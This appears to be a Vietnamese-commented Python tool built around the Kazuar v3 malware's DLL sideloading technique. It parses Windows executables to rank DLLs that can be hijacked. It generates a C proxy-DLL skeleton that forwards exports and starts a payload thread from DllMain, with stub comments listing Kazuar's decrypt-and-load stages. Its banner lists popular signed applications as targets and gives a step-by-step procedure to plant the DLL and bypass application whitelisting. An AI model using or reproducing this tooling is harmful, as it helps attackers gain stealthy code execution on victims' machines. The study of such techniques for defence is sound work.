"""
DLL Hijack cho EXE — Phân tích điều kiện & POC

Góp ý #3: Kỹ thuật DLL Hijack: Nếu input là EXE khác thì được không?
           Điều kiện cần là gì?

=== TRẢ LỜI ===

Kazuar v3 dùng DLL Sideloading qua HP application hợp lệ (có chữ ký số).
Câu hỏi: có thể dùng EXE khác (không phải HP) không?

ĐÁP ÁN: CÓ, nhưng cần thỏa các điều kiện sau:

1. EXE phải load DLL bằng tên (không full path)
   → LoadLibrary("target.dll") thay vì LoadLibrary("C:\\Windows\\...\\target.dll")

2. DLL search order phải cho phép hijack:
   → DLL không nằm trong KnownDLLs registry
   → DLL không nằm trong System32 trước application directory
   → EXE không dùng SafeDllSearchMode override

3. EXE phải có chữ ký số hợp lệ (optional nhưng quan trọng):
   → Để bypass application whitelisting
   → Để tăng trust level
   → EXE unsigned vẫn hoạt động nhưng dễ bị phát hiện hơn

4. DLL phải export đúng các function mà EXE cần:
   → Nếu EXE gọi function X từ DLL, proxy DLL phải export X
   → Có thể forward sang DLL gốc (DLL proxying)

5. EXE không được dùng các biện pháp bảo vệ:
   → Không dùng SetDefaultDllDirectories()
   → Không dùng AddDllDirectory() restrict
   → Không dùng LOAD_LIBRARY_SEARCH_SYSTEM32 flag

Script này:
- Phân tích PE file (EXE hoặc DLL) để tìm DLL dependencies
- Kiểm tra điều kiện DLL hijack khả thi
- Tạo DLL proxy skeleton (C code) nếu khả thi
- So sánh với Kazuar v3 approach

Sử dụng:
  python dll_hijack_exe.py analyze -i target.exe
  python dll_hijack_exe.py check -i target.exe --dll target.dll
  python dll_hijack_exe.py proxy -i original.dll -o proxy_skeleton.c
  python dll_hijack_exe.py compare
"""

import argparse
import os
import struct
import sys
from dataclasses import dataclass
from pathlib import Path
from typing import Optional


# Windows KnownDLLs — DLLs cached by SMSS, không thể hijack
KNOWN_DLLS = {
    "kernel32.dll", "kernelbase.dll", "ntdll.dll",
    "advapi32.dll", "clbcatq.dll", "combase.dll",
    "comdlg32.dll", "coml2.dll", "difxapi.dll",
    "gdi32.dll", "gdiplus.dll", "imagehlp.dll",
    "imm32.dll", "msctf.dll", "msvcrt.dll",
    "normaliz.dll", "nsi.dll", "ole32.dll",
    "oleaut32.dll", "psapi.dll", "rpcrt4.dll",
    "sechost.dll", "setupapi.dll", "shell32.dll",
    "shcore.dll", "shlwapi.dll", "user32.dll",
    "wldap32.dll", "wow64cpu.dll", "ws2_32.dll",
}

# DLLs thường bị hijack trong thực tế
COMMONLY_HIJACKED = {
    "version.dll", "winmm.dll", "dbghelp.dll",
    "dwmapi.dll", "cryptsp.dll", "cryptbase.dll",
    "profapi.dll", "sspicli.dll", "wintrust.dll",
    "userenv.dll", "mpr.dll", "msimg32.dll",
    "dhcpcsvc.dll", "iphlpapi.dll", "netapi32.dll",
    "dnsapi.dll", "rasadhlp.dll", "fwpuclnt.dll",
    "winnsi.dll", "nlaapi.dll", "wtsapi32.dll",
    "uxtheme.dll", "propsys.dll", "urlmon.dll",
}


@dataclass
class PEInfo:
    """Thông tin cơ bản từ PE header."""
    filename: str
    is_exe: bool
    is_64bit: bool
    is_dll: bool
    is_signed: bool
    imports: list[str]        # DLL names imported
    exports: list[str]        # Function names exported (nếu là DLL)
    import_details: dict      # DLL -> [function names]


@dataclass
class HijackCandidate:
    """Một DLL có thể bị hijack."""
    dll_name: str
    is_known_dll: bool
    is_commonly_hijacked: bool
    functions_needed: list[str]
    risk_level: str           # "high", "medium", "low"
    notes: list[str]


def parse_pe_imports(filepath: str) -> PEInfo:
    """
    Parse PE file để lấy import table.
    Minimal PE parser — chỉ đọc imports, không dùng thư viện ngoài.
    """
    with open(filepath, "rb") as f:
        data = f.read()

    if data[:2] != b"MZ":
        raise ValueError("Not a valid PE file (missing MZ header)")

    pe_offset = struct.unpack_from("<I", data, 0x3C)[0]
    if data[pe_offset:pe_offset+4] != b"PE\x00\x00":
        raise ValueError("Not a valid PE file (missing PE signature)")

    # COFF header
    machine = struct.unpack_from("<H", data, pe_offset + 4)[0]
    is_64bit = machine == 0x8664
    characteristics = struct.unpack_from("<H", data, pe_offset + 22)[0]
    is_dll = bool(characteristics & 0x2000)
    is_exe = not is_dll

    # Optional header
    opt_offset = pe_offset + 24
    opt_magic = struct.unpack_from("<H", data, opt_offset)[0]

    if opt_magic == 0x20b:  # PE32+
        num_rva_sizes = struct.unpack_from("<I", data, opt_offset + 108)[0]
        import_rva = struct.unpack_from("<I", data, opt_offset + 120)[0]
        import_size = struct.unpack_from("<I", data, opt_offset + 124)[0]
        # Security directory (chứa signature)
        if num_rva_sizes > 4:
            sec_rva = struct.unpack_from("<I", data, opt_offset + 144)[0]
            sec_size = struct.unpack_from("<I", data, opt_offset + 148)[0]
        else:
            sec_rva = sec_size = 0
        sections_offset = opt_offset + 240
    else:  # PE32
        num_rva_sizes = struct.unpack_from("<I", data, opt_offset + 92)[0]
        import_rva = struct.unpack_from("<I", data, opt_offset + 104)[0]
        import_size = struct.unpack_from("<I", data, opt_offset + 108)[0]
        if num_rva_sizes > 4:
            sec_rva = struct.unpack_from("<I", data, opt_offset + 128)[0]
            sec_size = struct.unpack_from("<I", data, opt_offset + 132)[0]
        else:
            sec_rva = sec_size = 0
        sections_offset = opt_offset + 224

    is_signed = sec_size > 0

    # Parse section headers
    num_sections = struct.unpack_from("<H", data, pe_offset + 6)[0]
    sections = []
    for i in range(num_sections):
        s_off = sections_offset + i * 40
        s_name = data[s_off:s_off+8].rstrip(b"\x00").decode("ascii", errors="replace")
        s_vsize = struct.unpack_from("<I", data, s_off + 8)[0]
        s_vaddr = struct.unpack_from("<I", data, s_off + 12)[0]
        s_rawsize = struct.unpack_from("<I", data, s_off + 16)[0]
        s_rawptr = struct.unpack_from("<I", data, s_off + 20)[0]
        sections.append((s_name, s_vaddr, s_vsize, s_rawptr, s_rawsize))

    def rva_to_offset(rva):
        for _, s_vaddr, s_vsize, s_rawptr, s_rawsize in sections:
            if s_vaddr <= rva < s_vaddr + s_vsize:
                return rva - s_vaddr + s_rawptr
        return None

    # Parse import directory
    imports = []
    import_details = {}

    if import_rva > 0:
        imp_offset = rva_to_offset(import_rva)
        if imp_offset is not None:
            idx = 0
            while True:
                entry_off = imp_offset + idx * 20
                if entry_off + 20 > len(data):
                    break

                ilt_rva = struct.unpack_from("<I", data, entry_off)[0]
                name_rva = struct.unpack_from("<I", data, entry_off + 12)[0]

                if name_rva == 0:
                    break

                name_offset = rva_to_offset(name_rva)
                if name_offset is None:
                    idx += 1
                    continue

                # Read null-terminated DLL name
                end = data.index(b"\x00", name_offset)
                dll_name = data[name_offset:end].decode("ascii", errors="replace")
                imports.append(dll_name)

                # Parse function names from ILT/IAT
                functions = []
                if ilt_rva > 0:
                    ilt_offset = rva_to_offset(ilt_rva)
                    if ilt_offset is not None:
                        f_idx = 0
                        entry_size = 8 if is_64bit else 4
                        while True:
                            f_off = ilt_offset + f_idx * entry_size
                            if f_off + entry_size > len(data):
                                break

                            if is_64bit:
                                thunk = struct.unpack_from("<Q", data, f_off)[0]
                                ordinal_flag = 1 << 63
                            else:
                                thunk = struct.unpack_from("<I", data, f_off)[0]
                                ordinal_flag = 1 << 31

                            if thunk == 0:
                                break

                            if thunk & ordinal_flag:
                                functions.append(f"Ordinal_{thunk & 0xFFFF}")
                            else:
                                hint_offset = rva_to_offset(thunk & 0x7FFFFFFF)
                                if hint_offset and hint_offset + 2 < len(data):
                                    fname_end = data.index(b"\x00", hint_offset + 2)
                                    fname = data[hint_offset+2:fname_end].decode(
                                        "ascii", errors="replace")
                                    functions.append(fname)

                            f_idx += 1

                import_details[dll_name] = functions
                idx += 1

    # Parse exports (nếu là DLL)
    exports = []
    if is_dll and opt_magic == 0x20b:
        export_rva = struct.unpack_from("<I", data, opt_offset + 112)[0]
        export_size = struct.unpack_from("<I", data, opt_offset + 116)[0]
    elif is_dll:
        export_rva = struct.unpack_from("<I", data, opt_offset + 96)[0]
        export_size = struct.unpack_from("<I", data, opt_offset + 100)[0]
    else:
        export_rva = export_size = 0

    if export_rva > 0:
        exp_offset = rva_to_offset(export_rva)
        if exp_offset is not None and exp_offset + 40 <= len(data):
            num_names = struct.unpack_from("<I", data, exp_offset + 24)[0]
            names_rva = struct.unpack_from("<I", data, exp_offset + 32)[0]
            names_offset = rva_to_offset(names_rva)
            if names_offset is not None:
                for i in range(min(num_names, 1000)):
                    name_ptr_off = names_offset + i * 4
                    if name_ptr_off + 4 > len(data):
                        break
                    name_rva_val = struct.unpack_from("<I", data, name_ptr_off)[0]
                    fname_offset = rva_to_offset(name_rva_val)
                    if fname_offset and fname_offset < len(data):
                        try:
                            end = data.index(b"\x00", fname_offset)
                            exports.append(
                                data[fname_offset:end].decode("ascii", errors="replace"))
                        except (ValueError, UnicodeDecodeError):
                            pass

    return PEInfo(
        filename=os.path.basename(filepath),
        is_exe=is_exe,
        is_64bit=is_64bit,
        is_dll=is_dll,
        is_signed=is_signed,
        imports=imports,
        exports=exports,
        import_details=import_details,
    )


def analyze_hijack_candidates(pe_info: PEInfo) -> list[HijackCandidate]:
    """Phân tích PE imports để tìm DLL hijack candidates."""
    candidates = []

    for dll_name in pe_info.imports:
        dll_lower = dll_name.lower()
        is_known = dll_lower in KNOWN_DLLS
        is_common = dll_lower in COMMONLY_HIJACKED
        functions = pe_info.import_details.get(dll_name, [])

        notes = []

        if is_known:
            notes.append("KnownDLL — KHÔNG thể hijack (cached bởi SMSS)")
            risk = "none"
        elif is_common:
            notes.append("Thường bị hijack trong thực tế")
            risk = "high"
        elif dll_lower.startswith("api-ms-") or dll_lower.startswith("ext-ms-"):
            notes.append("API Set — redirect qua OS, khó hijack")
            risk = "low"
        else:
            risk = "medium"
            notes.append("Có thể hijack nếu DLL không nằm trong System32")

        if len(functions) > 20:
            notes.append(f"Cần proxy {len(functions)} functions — phức tạp")
            if risk == "high":
                risk = "medium"
        elif len(functions) <= 5:
            notes.append(f"Chỉ cần proxy {len(functions)} functions — đơn giản")

        candidates.append(HijackCandidate(
            dll_name=dll_name,
            is_known_dll=is_known,
            is_commonly_hijacked=is_common,
            functions_needed=functions,
            risk_level=risk,
            notes=notes,
        ))

    return candidates


def generate_proxy_skeleton(dll_name: str, functions: list[str],
                            output_path: str) -> None:
    """
    Tạo C skeleton cho proxy DLL.
    Proxy DLL forward tất cả function calls sang DLL gốc,
    đồng thời chạy payload khi DllMain được gọi.
    """
    dll_base = os.path.splitext(dll_name)[0]

    lines = [
        f"// Proxy DLL skeleton for {dll_name}",
        f"// Generated by Kazuar v3 DLL Hijack Analyzer",
        f"// Educational purpose only",
        "",
        "#include <windows.h>",
        "",
        f'#pragma comment(linker, "/export:DllMain=DllMain")',
        "",
        "// === Forward declarations to original DLL ===",
        f"// Original DLL renamed to: {dll_base}_orig.dll",
        "",
        f"static HMODULE hOrigDll = NULL;",
        "",
    ]

    # Generate pragma comment linker exports
    for func in functions:
        if func.startswith("Ordinal_"):
            ordinal = func.split("_")[1]
            lines.append(
                f'#pragma comment(linker, "/export:{func}='
                f'{dll_base}_orig.Ordinal_{ordinal},@{ordinal},NONAME")')
        else:
            lines.append(
                f'#pragma comment(linker, "/export:{func}='
                f'{dll_base}_orig.{func}")')

    lines.extend([
        "",
        "// === Payload execution ===",
        "",
        "static void ExecutePayload(void) {",
        "    // TODO: Thay thế bằng logic decrypt + load stage tiếp theo",
        "    // Ví dụ Kazuar v3:",
        "    //   1. Đọc encrypted payload từ resource hoặc file",
        "    //   2. XOR decrypt (native_xor_three_key)",
        "    //   3. AES-256-CBC decrypt",
        "    //   4. Inflate (decompress)",
        "    //   5. Load .NET assembly vào memory",
        "    //   6. Gọi entry point trên thread mới",
        "}",
        "",
        "BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {",
        "    switch (reason) {",
        "    case DLL_PROCESS_ATTACH:",
        "        DisableThreadLibraryCalls(hModule);",
        "",
        f'        // Load original DLL',
        f'        hOrigDll = LoadLibraryA("{dll_base}_orig.dll");',
        "        if (!hOrigDll) {",
        f'            hOrigDll = LoadLibraryA("C:\\\\Windows\\\\System32\\\\{dll_name}");',
        "        }",
        "",
        "        // Execute payload trên thread riêng (tránh deadlock trong DllMain)",
        "        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)ExecutePayload,",
        "                     NULL, 0, NULL);",
        "        break;",
        "",
        "    case DLL_PROCESS_DETACH:",
        "        if (hOrigDll) FreeLibrary(hOrigDll);",
        "        break;",
        "    }",
        "    return TRUE;",
        "}",
    ])

    with open(output_path, "w") as f:
        f.write("\n".join(lines))

    print(f"[+] Proxy skeleton saved: {output_path}")
    print(f"    Functions forwarded: {len(functions)}")
    print(f"    Original DLL rename: {dll_name} -> {dll_base}_orig.dll")


def print_analysis(pe_info: PEInfo, candidates: list[HijackCandidate]) -> None:
    """In kết quả phân tích."""
    print(f"\n{'='*60}")
    print(f"DLL HIJACK ANALYSIS: {pe_info.filename}")
    print(f"{'='*60}")
    print(f"  Type:    {'EXE' if pe_info.is_exe else 'DLL'}")
    print(f"  Arch:    {'x64' if pe_info.is_64bit else 'x86'}")
    print(f"  Signed:  {'Yes' if pe_info.is_signed else 'No'}")
    print(f"  Imports: {len(pe_info.imports)} DLLs")

    if pe_info.is_signed:
        print(f"\n  [+] EXE có chữ ký số → tốt cho bypass whitelisting")
    else:
        print(f"\n  [!] EXE không có chữ ký số → dễ bị phát hiện hơn")

    # Phân loại candidates
    high = [c for c in candidates if c.risk_level == "high"]
    medium = [c for c in candidates if c.risk_level == "medium"]
    low = [c for c in candidates if c.risk_level == "low"]
    none_ = [c for c in candidates if c.risk_level == "none"]

    print(f"\n--- Hijack Candidates ---")
    print(f"  HIGH risk:   {len(high)}")
    print(f"  MEDIUM risk: {len(medium)}")
    print(f"  LOW risk:    {len(low)}")
    print(f"  Not viable:  {len(none_)}")

    if high:
        print(f"\n  === HIGH RISK (nên thử trước) ===")
        for c in high:
            print(f"\n  [{c.dll_name}]")
            print(f"    Functions: {len(c.functions_needed)}")
            for note in c.notes:
                print(f"    → {note}")
            if c.functions_needed[:5]:
                print(f"    Sample exports needed: {', '.join(c.functions_needed[:5])}")

    if medium:
        print(f"\n  === MEDIUM RISK ===")
        for c in medium:
            print(f"\n  [{c.dll_name}]")
            print(f"    Functions: {len(c.functions_needed)}")
            for note in c.notes:
                print(f"    → {note}")

    print(f"\n--- So sánh với Kazuar v3 ---")
    print(f"  Kazuar v3 dùng: HP application (có chữ ký số)")
    print(f"  DLL hijacked:   hpbprndiLOC.dll (HP-specific DLL)")
    print(f"  Ưu điểm HP:     Trusted vendor + ít functions cần proxy")
    print(f"  EXE hiện tại:   {pe_info.filename}")
    if pe_info.is_signed:
        print(f"  → Có chữ ký → phù hợp cho DLL sideloading")
    else:
        print(f"  → Không có chữ ký → cần cân nhắc thêm")


def print_comparison() -> None:
    """So sánh DLL Hijack approaches."""
    print("""
╔══════════════════════════════════════════════════════════════╗
║          DLL HIJACK: DLL vs EXE — So sánh chi tiết          ║
╠══════════════════════════════════════════════════════════════╣
║                                                              ║
║  KAZUAR V3 APPROACH (DLL Sideloading):                       ║
║  ─────────────────────────────────────                       ║
║  • Target: HP application (FutureSmart)                      ║
║  • DLL: hpbprndiLOC.dll                                      ║
║  • Ưu điểm:                                                 ║
║    - HP EXE có chữ ký Microsoft/HP → bypass whitelisting     ║
║    - DLL search order: app dir > system32                    ║
║    - Ít functions cần proxy                                  ║
║  • Nhược điểm:                                               ║
║    - Phụ thuộc 1 vendor cụ thể                               ║
║    - Nếu HP patch → kỹ thuật fail                            ║
║                                                              ║
║  MỞ RỘNG: EXE KHÁC CÓ ĐƯỢC KHÔNG?                           ║
║  ─────────────────────────────────────                       ║
║  ĐÁP ÁN: CÓ. Điều kiện:                                    ║
║                                                              ║
║  1. EXE load DLL bằng tên (không full path)                  ║
║     LoadLibrary("target.dll")  ✓                             ║
║     LoadLibrary("C:\\\\...\\\\target.dll")  ✗                   ║
║                                                              ║
║  2. DLL KHÔNG nằm trong KnownDLLs                            ║
║     kernel32.dll, ntdll.dll, ...  ✗ (cached bởi SMSS)        ║
║     version.dll, dbghelp.dll      ✓ (không cached)           ║
║                                                              ║
║  3. EXE nên có chữ ký số (tăng trust)                       ║
║     Signed vendor app  → bypass AppLocker/WDAC               ║
║     Unsigned app       → vẫn chạy nhưng dễ bị phát hiện     ║
║                                                              ║
║  4. DLL exports phải match                                   ║
║     Proxy DLL forward calls → original DLL                   ║
║     Ít functions = dễ implement                              ║
║                                                              ║
║  5. Không có protection flags                                ║
║     SetDefaultDllDirectories()     → blocks hijack           ║
║     LOAD_LIBRARY_SEARCH_SYSTEM32   → blocks hijack           ║
║     Manifest with <dependentAssembly> → SxS redirect         ║
║                                                              ║
║  DANH SÁCH EXE PHỔ BIẾN CÓ THỂ HIJACK:                     ║
║  ─────────────────────────────────────                       ║
║  • Microsoft Edge (msedge.exe)                               ║
║  • Adobe Reader (AcroRd32.exe)                               ║
║  • 7-Zip (7z.exe)                                            ║
║  • Notepad++ (notepad++.exe)                                 ║
║  • VLC (vlc.exe)                                             ║
║  • Python (python.exe)                                       ║
║  • Node.js (node.exe)                                        ║
║  → Mỗi EXE cần phân tích riêng bằng tool này                ║
║                                                              ║
║  QUY TRÌNH THỰC HIỆN:                                        ║
║  ────────────────────                                        ║
║  1. python dll_hijack_exe.py analyze -i target.exe           ║
║  2. Chọn DLL candidate (HIGH risk)                           ║
║  3. python dll_hijack_exe.py proxy -i orig.dll -o proxy.c    ║
║  4. Compile proxy DLL                                        ║
║  5. Đặt proxy DLL cạnh EXE                                  ║
║  6. EXE load proxy DLL → proxy chạy payload + forward        ║
║     calls sang DLL gốc                                       ║
║                                                              ║
║  SO SÁNH APPROACH:                                           ║
║  ┌────────────┬──────────────┬──────────────┐                ║
║  │            │ DLL Input    │ EXE Input    │                ║
║  ├────────────┼──────────────┼──────────────┤                ║
║  │ Flexibility│ Chỉ 1 target │ Nhiều target │                ║
║  │ Stealth    │ Cao (vendor) │ Tùy EXE      │                ║
║  │ Complexity │ Thấp         │ Trung bình   │                ║
║  │ Durability │ Thấp (patch) │ Cao (nhiều)  │                ║
║  └────────────┴──────────────┴──────────────┘                ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
""")


def main():
    parser = argparse.ArgumentParser(
        description="Kazuar v3 DLL Hijack Analyzer — EXE compatibility check",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Ví dụ:
  # Phân tích EXE tìm DLL hijack candidates:
  python dll_hijack_exe.py analyze -i target.exe

  # Tạo proxy DLL skeleton:
  python dll_hijack_exe.py proxy -i version.dll -o proxy_version.c

  # So sánh DLL vs EXE approach:
  python dll_hijack_exe.py compare"""
    )

    sub = parser.add_subparsers(dest="command", required=True)

    analyze_cmd = sub.add_parser("analyze", help="Phân tích PE file")
    analyze_cmd.add_argument("-i", "--input", required=True, help="PE file (EXE hoặc DLL)")

    proxy_cmd = sub.add_parser("proxy", help="Tạo proxy DLL skeleton")
    proxy_cmd.add_argument("-i", "--input", required=True, help="Original DLL để proxy")
    proxy_cmd.add_argument("-o", "--output", required=True, help="Output C file")

    sub.add_parser("compare", help="So sánh DLL vs EXE approach")

    args = parser.parse_args()

    if args.command == "analyze":
        if not os.path.isfile(args.input):
            print(f"[!] Không tìm thấy: {args.input}")
            sys.exit(1)

        pe_info = parse_pe_imports(args.input)
        candidates = analyze_hijack_candidates(pe_info)
        print_analysis(pe_info, candidates)

        # Gợi ý tạo proxy cho candidate tốt nhất
        best = [c for c in candidates if c.risk_level == "high"]
        if best:
            print(f"\n[*] Gợi ý: tạo proxy cho {best[0].dll_name}:")
            print(f"    python dll_hijack_exe.py proxy "
                  f"-i {best[0].dll_name} -o proxy_{best[0].dll_name.replace('.dll', '.c')}")

    elif args.command == "proxy":
        if not os.path.isfile(args.input):
            print(f"[!] Không tìm thấy: {args.input}")
            sys.exit(1)

        pe_info = parse_pe_imports(args.input)
        if not pe_info.exports:
            print(f"[!] Không tìm thấy exports trong {args.input}")
            print(f"[*] Thử phân tích EXE trước để biết functions cần proxy:")
            print(f"    python dll_hijack_exe.py analyze -i target.exe")
            sys.exit(1)

        generate_proxy_skeleton(pe_info.filename, pe_info.exports, args.output)

    elif args.command == "compare":
        print_comparison()


if __name__ == "__main__":
    main()
